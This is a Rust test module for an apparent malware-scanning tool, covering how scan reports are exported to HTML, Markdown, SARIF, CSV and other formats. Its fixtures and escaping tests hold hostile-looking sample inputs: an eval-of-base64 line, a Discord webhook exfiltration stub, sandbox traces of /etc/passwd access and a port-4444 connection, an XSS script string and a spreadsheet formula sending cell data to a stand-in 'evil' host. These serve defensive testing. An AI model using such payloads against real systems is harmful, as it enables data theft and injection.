
    fn sample_sandbox() -> SandboxReport {
        SandboxReport {
            engine: format!("kalascan-sandbox/{}", env!("CARGO_PKG_VERSION")),
            available: true,
            image: "kalascan-sandbox:latest".into(),
            files_analyzed: 1,
            executions: vec![SandboxExecution {
                file_path: "dist/evil.elf".into(),
                file_type: "ELF".into(),
                architecture: "x86_64".into(),
                exit_code: Some(0),
                timed_out: false,
                duration_ms: 420,
                syscalls: 37,
                processes: vec!["/tmp/sample".into(), "/bin/sh".into()],
                network_attempts: vec!["connect(3, 1.2.3.4:4444)".into()],
                file_accesses: vec!["openat: /etc/passwd".into()],
                indicators: vec![
                    "Sandbox: outbound network attempt".into(),
                    "Sandbox: credential file access".into(),
                ],
                attack: vec![AttackTechnique {
                    id: "T1071".into(),
                    name: "Application Layer Protocol".into(),
                    tactic: "Command and Control".into(),
                }],
                trace_excerpt: vec!["execve(\"/tmp/sample\") = 0".into()],
            }],
            attack_techniques: vec![AttackTechnique {
                id: "T1071".into(),
                name: "Application Layer Protocol".into(),
                tactic: "Command and Control".into(),
            }],
            notes: vec!["Container network disabled".into()],
        }
    }

    fn sample_ttp() -> TtpReport {
        TtpReport {
            engine: format!("kalascan-ttp/{}", env!("CARGO_PKG_VERSION")),
            techniques: vec![TtpTechnique {
                id: "T1071".into(),
                name: "Application Layer Protocol".into(),
                tactic: "Command and Control".into(),
                sources: vec!["rule:Discord Webhook".into(), "sandbox".into()],
                observations: 2,
                severity: "high".into(),
            }],
            tactics: vec![TacticSummary {
                tactic: "Command and Control".into(),
                techniques: vec!["T1071".into()],
                observations: 2,
            }],
            coverage_score: 7,
            notes: vec!["1 techniques across 1 tactics observed.".into()],
        }
    }

    pub(super) fn sample_result() -> ScanResult {
        ScanResult {
            id: "test-123".into(),
            repo_url: "https://github.com/example/repo".into(),
            timestamp: "2026-07-27T12:00:00Z".into(),
            total_files: 100,
            scanned_files: 45,
            total_matches: 3,
            risk_score: 75,
            ai_analysis: Some(AiAnalysis {
                is_malicious: true,
                risk_score: 80,
                malware_type: "Information Stealer".into(),
                threat_summary: "Collects browser credentials and sends via webhook.".into(),
                suspicious_lines: vec![
                    "eval(base64.b64decode(encoded))".into(),
                    "discord.com/api/webhooks/...".into(),
                ],
                recommendation: "Do Not Execute".into(),
                on_agent_text: false,
            }),
            triage: Some(sample_triage()),
            deobfuscation: Some(sample_deobfuscation()),
            emulation: Some(sample_emulation()),
            ttp: Some(sample_ttp()),
            sandbox: Some(sample_sandbox()),
            rule_matches: vec![
                RuleMatch {
                    file_path: "src/main.py".into(),
                    line_number: 42,
                    matched_pattern: "Discord Webhook".into(),
                    severity: "critical".into(),
                    context: "requests.post('https://discord.com/api/webhooks/...')".into(),
                },
                RuleMatch {
                    file_path: "src/utils.py".into(),
                    line_number: 15,
                    matched_pattern: "eval() Usage".into(),
                    severity: "high".into(),
                    context: "eval(base64_decode(data))".into(),
                },
                RuleMatch {
                    file_path: "src/config.py".into(),
                    line_number: 3,
                    matched_pattern: "Generic API Key".into(),
                    severity: "high".into(),
                    context: format!("api_key = 'sk-abc123def{}'", "456"),
                },
            ],
            status: "completed".into(),
            duration_ms: None,
            iocs: Vec::new(),
            score_breakdown: None,
            warnings: Vec::new(),
        }
    }

    #[test]
    fn test_risk_score_to_level() {
        assert_eq!(risk_score_to_level(0), "safe");
        assert_eq!(risk_score_to_level(15), "safe");
        assert_eq!(risk_score_to_level(29), "safe");
        assert_eq!(risk_score_to_level(30), "warning");
        assert_eq!(risk_score_to_level(50), "warning");
        assert_eq!(risk_score_to_level(69), "warning");
        assert_eq!(risk_score_to_level(70), "danger");
        assert_eq!(risk_score_to_level(100), "danger");
    }

    #[test]
    fn test_render_risk_badge() {
        let (cls, lbl) = render_risk_badge(15);
        assert!(cls.contains("green"));
        assert!(lbl.contains("SAFE"));
        let (cls, lbl) = render_risk_badge(50);
        assert!(cls.contains("yellow"));
        assert!(lbl.contains("WARNING"));
        let (cls, lbl) = render_risk_badge(85);
        assert!(cls.contains("red"));
        assert!(lbl.contains("HIGH RISK"));
    }

    #[test]
    fn test_export_markdown_contains_sections() {
        let r = sample_result();
        let md = export_markdown(&r);
        assert!(md.contains("KalaScan Report"));
        assert!(md.contains("Risk Score"));
        assert!(md.contains("Summary"));
        assert!(md.contains("AI Deep Analysis"));
        assert!(md.contains("Rule Matches"));
        assert!(md.contains("HIGH RISK"));
        assert!(md.contains("Rule Matches") && md.contains("3"));
        assert!(md.contains("Information Stealer"));
        assert!(md.contains("Discord Webhook"));
        assert!(md.contains("Deep Static Triage"));
        assert!(md.contains("T1055"));
        assert!(md.contains("UPX"));
        assert!(md.contains("Deobfuscation"));
        assert!(md.contains("Safe Static Emulation"));
        assert!(md.contains("T1059.001"));
        assert!(md.contains("Docker Sandbox"));
        assert!(md.contains("TTP / ATT&CK Coverage"));
        assert!(md.contains("T1071"));
    }

    #[test]
    fn warnings_are_shown_in_markdown_and_html() {
        let mut r = sample_result();
        assert!(!export_markdown(&r).contains("## Warnings"));
        assert!(!export_html(&r).contains("Warnings</h2>"));
        r.warnings = vec!["OSV lookup failed: <timeout> | not checked".into()];
        assert!(export_markdown(&r)
            .contains("## Warnings\n\n- OSV lookup failed: <timeout> \\| not checked\n\n"));
        assert!(export_html(&r).contains(
            "Warnings</h2>\n      <ul class=\"list-disc list-inside\"><li>OSV lookup failed: &lt;timeout&gt; | not checked</li></ul>"
        ));
    }

    #[test]
    fn test_export_markdown_no_triage() {
        let mut r = sample_result();
        r.triage = None;
        let md = export_markdown(&r);
        assert!(md.contains("Deep static triage was not performed"));
    }

    #[test]
    fn test_export_markdown_no_ai() {
        let mut r = sample_result();
        r.ai_analysis = None;
        let md = export_markdown(&r);
        assert!(md.contains("AI analysis was not performed"));
    }

    #[test]
    fn test_export_markdown_no_matches() {
        let mut r = sample_result();
        r.rule_matches.clear();
        r.total_matches = 0;
        let md = export_markdown(&r);
        assert!(md.contains("No rule matches found"));
    }

    #[test]
    fn test_export_html_contains_sections() {
        let r = sample_result();
        let html = export_html(&r);
        assert!(html.contains("KalaScan Report"));
        assert!(html.contains("AI Deep Analysis"));
        assert!(html.contains("Rule Matches"));
        assert!(html.contains("Information Stealer"));
        assert!(html.contains("Discord Webhook"));
        assert!(html.contains("bg-red-500"));
        assert!(html.contains("Deep Static Triage"));
        assert!(html.contains("T1055"));
        assert!(html.contains("UPX"));
        assert!(html.contains("Deobfuscation"));
        assert!(html.contains("Safe Static Emulation"));
        assert!(html.contains("T1059.001"));
        assert!(html.contains("Docker Sandbox"));
        assert!(html.contains("TTP / ATT&CK Coverage"));
        assert!(html.contains("T1071"));
    }

    #[test]
    fn test_export_markdown_no_sandbox() {
        let mut r = sample_result();
        r.sandbox = None;
        let md = export_markdown(&r);
        assert!(md.contains("Docker sandbox was not enabled"));
    }

    #[test]
    fn test_export_html_no_ttp() {
        let mut r = sample_result();
        r.ttp = None;
        let html = export_html(&r);
        assert!(html.contains("TTP mapping was not performed"));
    }

    #[test]
    fn test_export_markdown_no_deobfuscation() {
        let mut r = sample_result();
        r.deobfuscation = None;
        let md = export_markdown(&r);
        assert!(md.contains("Deobfuscation was not performed"));
    }

    #[test]
    fn test_export_html_no_emulation() {
        let mut r = sample_result();
        r.emulation = None;
        let html = export_html(&r);
        assert!(html.contains("Static emulation was not performed"));
    }

    #[test]
    fn test_export_html_no_triage() {
        let mut r = sample_result();
        r.triage = None;
        let html = export_html(&r);
        assert!(html.contains("Deep static triage was not performed"));
    }

    #[test]
    fn test_export_html_no_ai() {
        let mut r = sample_result();
        r.ai_analysis = None;
        let html = export_html(&r);
        assert!(html.contains("AI analysis was not performed"));
    }

    #[test]
    fn test_export_html_no_matches() {
        let mut r = sample_result();
        r.rule_matches.clear();
        r.total_matches = 0;
        let html = export_html(&r);
        assert!(html.contains("No rule matches found"));
    }

    #[test]
    fn test_export_html_escapes_html() {
        let mut r = sample_result();
        r.repo_url = "https://evil.com/?x=<script>alert(1)</script>".into();
        r.rule_matches[0].context = "<bad>context</bad>".into();
        let html = export_html(&r);
        assert!(!html.contains("<script>"));
        assert!(html.contains("&lt;script&gt;"));
        assert!(html.contains("&lt;bad&gt;"));
    }

    /// The report opens offline and fetches nothing: its stylesheet is
    /// inline, and every class the page uses has a rule in it.
    #[test]
    fn html_report_loads_nothing() {
        let full = sample_result();
        let mut calm = sample_result();
        calm.risk_score = 10;
        calm.warnings = vec!["OSV lookup failed".into()];
        calm.ai_analysis.as_mut().unwrap().is_malicious = false;
        calm.rule_matches[0].severity = "medium".into();
        calm.rule_matches[1].severity = "low".into();
        calm.sandbox.as_mut().unwrap().available = false;
        for tool in &mut calm.triage.as_mut().unwrap().tools {
            tool.available = false;
        }
        let mut bare = sample_result();
        bare.risk_score = 40;
        bare.rule_matches.clear();
        (bare.ai_analysis, bare.triage, bare.deobfuscation) = (None, None, None);
        (bare.emulation, bare.ttp, bare.sandbox) = (None, None, None);
        let pages = [full, calm, bare].map(|r| export_html(&r));

        let loads =
            regex::Regex::new(r#"(?i)<script[^>]*\ssrc=|<link[^>]*\shref="http|@import|url\("#)
                .unwrap();
        let class = regex::Regex::new(r#"class=\\?"([^"\\]*)"#).unwrap();
        // The template too, for the classes of a branch no page above took.
        let sources = pages
            .iter()
            .map(String::as_str)
            .chain([include_str!("export/html.rs")]);
        for source in sources {
            assert!(!loads.is_match(source), "{:?}", loads.find(source));
            let names = class
                .captures_iter(source)
                .flat_map(|c| c.get(1).unwrap().as_str().split_whitespace())
                .filter(|name| !name.contains('{'));
            for name in names {
                let selector: String = name
                    .chars()
                    .flat_map(|c| {
                        // `py-0.5` is `.py-0\.5` in the stylesheet.
                        (!c.is_ascii_alphanumeric() && c != '-' && c != '_')
                            .then_some('\\')
                            .into_iter()
                            .chain([c])
                    })
                    .collect();
                let rule =
                    regex::Regex::new(&format!(r"\.{}[{{,:>]", regex::escape(&selector))).unwrap();
                assert!(
                    rule.is_match(html::REPORT_CSS),
                    "no CSS rule for class {name}"
                );
            }
        }
        assert!(pages[0].contains("<style>") && pages[0].contains(".bg-gray-950{"));
    }

    #[test]
    fn test_markdown_pipe_escaped() {
        let mut r = sample_result();
        r.rule_matches[0].context = "value | more | data".into();
        let md = export_markdown(&r);
        assert!(md.contains("value \\| more \\| data"));
    }

    #[test]
    fn sarif_output_has_valid_shape() {
        let r = sample_result();
        let parsed: serde_json::Value = serde_json::from_str(&export_sarif(&r)).unwrap();

        assert_eq!(parsed["version"], "2.1.0");
        assert_eq!(
            parsed["$schema"],
            "https://json.schemastore.org/sarif-2.1.0.json"
        );
        let run = &parsed["runs"][0];
        assert_eq!(run["tool"]["driver"]["name"], "KalaScan");

        let rules = run["tool"]["driver"]["rules"].as_array().unwrap();
        assert!(!rules.is_empty());
        for rule in rules {
            assert!(rule["id"].as_str().is_some_and(|s| !s.is_empty()));
        }

        let results = run["results"].as_array().unwrap();
        assert_eq!(results.len(), r.rule_matches.len());
        for result in results {
            // Every result must point at a declared rule.
            let index = result["ruleIndex"].as_u64().unwrap() as usize;
            assert_eq!(rules[index]["id"], result["ruleId"]);
            let location = &result["locations"][0]["physicalLocation"];
            assert!(location["artifactLocation"]["uri"].as_str().is_some());
            assert!(location["region"]["startLine"].as_u64().is_some());
            assert!(result["partialFingerprints"]["kalascan/v2"]
                .as_str()
                .is_some_and(|s| !s.is_empty()));
        }
    }

    #[test]
    fn sarif_locations_are_uris_and_history_commit_is_a_property() {
        let mut r = sample_result();
        let commit = "031a028c1f4e2b7d9a0c3e5f7a9b1d3f5e7a9c1b";
        r.rule_matches[0].file_path = format!("{}:src/old file#1.js", commit);
        r.rule_matches.truncate(1);
        let parsed: serde_json::Value = serde_json::from_str(&export_sarif(&r)).unwrap();
        let result = &parsed["runs"][0]["results"][0];
        assert_eq!(
            result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"],
            "src/old%20file%231.js"
        );
        assert_eq!(result["properties"]["commit"], commit);
    }

    #[test]
    fn sarif_rules_carry_a_security_severity() {
        let parsed: serde_json::Value =
            serde_json::from_str(&export_sarif(&sample_result())).unwrap();
        let rules = parsed["runs"][0]["tool"]["driver"]["rules"]
            .as_array()
            .unwrap();
        let discord = rules
            .iter()
            .find(|r| r["name"] == "Discord Webhook")
            .unwrap();
        assert_eq!(discord["properties"]["security-severity"], "9.5");
    }

    fn finding(name: &str) -> RuleMatch {
        RuleMatch {
            file_path: "package.json".into(),
            line_number: 1,
            matched_pattern: name.into(),
            severity: "high".into(),
            context: String::new(),
        }
    }

    #[test]
    fn rule_id_is_the_name_without_its_value() {
        assert_eq!(rule_id("Discord Webhook"), "discord-webhook");
        assert_eq!(
            rule_id("Typo-squat Suspect: expresss (looks like express)"),
            "typo-squat-suspect"
        );
        // Not a finding of KalaScan's own: the whole name is the rule.
        assert_eq!(rule_id("YARA Rule: x"), "yara-rule--x");
    }

    #[test]
    fn sarif_rules_say_what_the_rules_hold_and_no_more() {
        let mut r = sample_result();
        r.rule_matches.extend([
            finding("Known Vulnerability: CVE-2020-0001 in a@1.0.0"),
            finding("Known Vulnerability: CVE-2020-0002 in b@1.0.0"),
        ]);
        let parsed: serde_json::Value = serde_json::from_str(&export_sarif(&r)).unwrap();
        let run = &parsed["runs"][0];
        let rules = run["tool"]["driver"]["rules"].as_array().unwrap();
        let rule = |id: &str| rules.iter().find(|r| r["id"] == id).unwrap();

        let discord = rule("discord-webhook");
        let builtin = crate::scanner::build_rules();
        let described = builtin
            .iter()
            .find(|r| r.name == "Discord Webhook")
            .unwrap();
        assert_eq!(discord["fullDescription"]["text"], described.description);
        assert_eq!(
            discord["helpUri"],
            "https://attack.mitre.org/techniques/T1567/004/"
        );
        let help = discord["help"]["text"].as_str().unwrap();
        assert!(help.contains("T1567.004") && help.contains("OB0010 Exfiltration"));

        // One rule for both advisories; no description and no technique to state.
        let known: Vec<_> = rules
            .iter()
            .filter(|r| r["name"] == "Known Vulnerability")
            .collect();
        assert_eq!(known.len(), 1);
        assert_eq!(known[0]["id"], "known-vulnerability");
        for absent in ["fullDescription", "help", "helpUri"] {
            assert!(known[0].get(absent).is_none(), "{absent}");
        }
        let results = run["results"].as_array().unwrap();
        let of_rule: Vec<_> = results
            .iter()
            .filter(|r| r["ruleId"] == "known-vulnerability")
            .collect();
        assert_eq!(of_rule.len(), 2);
        assert!(of_rule[1]["message"]["text"]
            .as_str()
            .unwrap()
            .contains("CVE-2020-0002"));
    }

    #[test]
    fn json_findings_carry_rule_info_and_read_back_unchanged() {
        let mut r = sample_result();
        r.rule_matches
            .push(finding("Known Vulnerability: CVE-2020-0001 in a@1.0.0"));
        let json = serde_json::to_value(&r).unwrap();
        let discord = &json["rule_matches"][0];
        assert_eq!(discord["matched_pattern"], "Discord Webhook");
        assert_eq!(discord["line_number"], 42);
        assert_eq!(discord["rule_id"], "discord-webhook");
        assert!(discord["description"]
            .as_str()
            .is_some_and(|d| !d.is_empty()));
        assert_eq!(discord["attack"][0]["id"], "T1567.004");
        assert_eq!(discord["mbc"][0], "OB0010 Exfiltration");
        // A finding raised by code: the id, and no field for what is not known.
        let known = json["rule_matches"][3].as_object().unwrap();
        assert_eq!(known["rule_id"], "known-vulnerability");
        for absent in ["description", "attack", "mbc"] {
            assert!(!known.contains_key(absent), "{absent}");
        }
        let back: ScanResult = serde_json::from_value(json).unwrap();
        assert_eq!(back.rule_matches, r.rule_matches);
    }

    #[test]
    fn sarif_severity_maps_to_level() {
        assert_eq!(sarif_level("critical"), "error");
        assert_eq!(sarif_level("medium"), "warning");
        assert_eq!(sarif_level("low"), "note");
    }

    #[test]
    fn csv_quotes_fields_with_commas() {
        let mut r = sample_result();
        r.rule_matches[0].context = "a, b \"c\"".into();
        let csv = export_csv(&r);
        assert!(csv.starts_with("severity,rule,file,line,context,rule_id\n"));
        assert!(csv.contains("\"a, b \"\"c\"\"\",discord-webhook\n"));
    }

    #[test]
    fn csv_cells_never_start_a_formula() {
        let mut r = sample_result();
        r.rule_matches[0].context = "=HYPERLINK(\"http://evil/?\"&A1)".into();
        r.rule_matches[0].file_path = "@cmd.js".into();
        let csv = export_csv(&r);
        assert!(
            csv.contains("\"'=HYPERLINK(\"\"http://evil/?\"\"&A1)\""),
            "{}",
            csv
        );
        assert!(csv.contains(",'@cmd.js,"));
    }

    #[test]
    fn markdown_cells_escape_pipes_everywhere() {
        let mut r = sample_result();
        r.rule_matches[0].file_path = "src/a|b.js".into();
        r.rule_matches[0].context = "x | y\nz".into();
        let md = export_markdown(&r);
        assert!(md.contains("src/a\\|b.js"));
        assert!(md.contains("x \\| y z"));
    }

    #[test]
    fn junit_counts_findings_as_failures() {
        let mut r = sample_result();
        r.rule_matches[0].context = "<script>alert(1)</script>".into();
        let xml = export_junit(&r);
        assert!(xml.contains("<testsuite name=\"kalascan\""));
        assert!(xml.contains(&format!("tests=\"{}\"", r.rule_matches.len())));
        assert!(xml.contains("&lt;script&gt;alert(1)&lt;/script&gt;"));
        // ESC and form feed are illegal in XML 1.0 and must not reach the file.
        r.rule_matches[0].context = "echo \u{1b}[31mred\u{0c}".into();
        let xml = export_junit(&r);
        assert!(xml.contains("echo [31mred"));
        assert!(!xml.contains('\u{1b}') && !xml.contains('\u{0c}'));
    }

    #[test]
    fn github_annotations_escape_workflow_commands() {
        let mut r = sample_result();
        r.rule_matches[0].file_path = "src/a,b.ts".into();
        r.rule_matches[0].context = "100%\ndone".into();
        let out = export_github(&r);
        assert!(out.starts_with("::error file="));
        assert!(out.contains("src/a%2Cb.ts"));
        assert!(out.contains("100%25%0Adone"));
    }

    #[test]
    fn github_annotations_and_text_show_control_characters_inert() {
        let mut r = sample_result();
        r.rule_matches[0].context = "\u{1b}]0;T\u{7}eval(".into();
        let out = export_github(&r);
        assert!(!out.contains(['\u{1b}', '\u{7}']), "{:?}", out);
        assert!(out.contains("\\u{1b}]0;T\\u{7}eval("), "{:?}", out);

        assert_eq!(inert("a\tb\r\nc\u{9b}"), "a\tb\\r\n     | c\\u{9b}");
        assert_eq!(
            no_workflow_commands("x ::ok\n  ::error::y\n::notice::z"),
            "x ::ok\n  \\::error::y\n\\::notice::z"
        );
    }

    #[test]
    fn cyclonedx_emits_components_with_purls() {
        let pkgs = vec![
            crate::cve::DependencyPackage {
                name: "lodash".into(),
                version: "4.17.21".into(),
                ecosystem: "npm".into(),
                manifest_file: "package.json".into(),
            },
            crate::cve::DependencyPackage {
                name: "serde".into(),
                version: "1.0.0".into(),
                ecosystem: "crates.io".into(),
                manifest_file: "Cargo.lock".into(),
            },
        ];
        let json = export_cyclonedx(&pkgs, std::path::Path::new("my-repo"));
        assert!(json.contains("\"bomFormat\":\"CycloneDX\""));
        assert!(json.contains("pkg:npm/lodash@4.17.21"));
        assert!(json.contains("pkg:cargo/serde@1.0.0"));
        assert!(json.contains("\"name\":\"my-repo\""));
    }

    #[test]
    fn cyclonedx_purls_for_go_maven_nuget_rubygems_and_composer() {
        let package = |ecosystem: &str, name: &str, version: &str| crate::cve::DependencyPackage {
            name: name.into(),
            version: version.into(),
            ecosystem: ecosystem.into(),
            manifest_file: "manifest".into(),
        };
        let pkgs = vec![
            package("Go", "github.com/gin-gonic/gin", "v1.9.1"),
            package("Maven", "org.apache.logging.log4j:log4j-core", "2.14.1"),
            package("NuGet", "Newtonsoft.Json", "13.0.1"),
            package("RubyGems", "actionpack", "7.0.4"),
            package("Packagist", "monolog/monolog", "3.5.0"),
        ];
        let json = export_cyclonedx(&pkgs, std::path::Path::new("repo"));
        let parsed: serde_json::Value = serde_json::from_str(&json).unwrap();
        let purls: Vec<&str> = parsed["components"]
            .as_array()
            .unwrap()
            .iter()
            .map(|c| c["purl"].as_str().unwrap())
            .collect();
        assert_eq!(
            purls,
            [
                "pkg:golang/github.com/gin-gonic/gin@v1.9.1",
                "pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1",
                "pkg:nuget/Newtonsoft.Json@13.0.1",
                "pkg:gem/actionpack@7.0.4",
                "pkg:composer/monolog/monolog@3.5.0",
            ]
        );
        // The CycloneDX component name stays the OSV name (`group:artifact`).
        assert_eq!(
            parsed["components"][1]["name"],
            "org.apache.logging.log4j:log4j-core"
        );
    }
}
